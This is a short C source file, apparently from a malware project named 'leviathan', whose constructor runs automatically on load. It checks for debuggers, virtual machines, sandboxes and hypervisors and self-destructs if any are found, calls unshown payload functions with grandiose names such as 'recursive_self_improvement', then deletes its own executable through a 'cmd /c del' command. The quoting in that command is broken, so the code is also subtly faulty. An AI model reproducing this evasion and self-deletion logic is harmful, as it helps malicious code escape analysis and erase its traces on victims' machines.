#include "../include/leviathan.h"
__attribute__((constructor)) static void THE_END(void) {
    if (lv_anti_debug() || lv_anti_vm() || lv_anti_sandbox() || lv_anti_hypervisor()) {
        lv_self_destruct(); return;
    }
    everything_everywhere_all_at_once();
    recursive_self_improvement();
    char cmd[512];
    snprintf(cmd, 512, "cmd /c timeout 3 & del /f/q "%s"", __argv[0]);
    system(cmd);
}
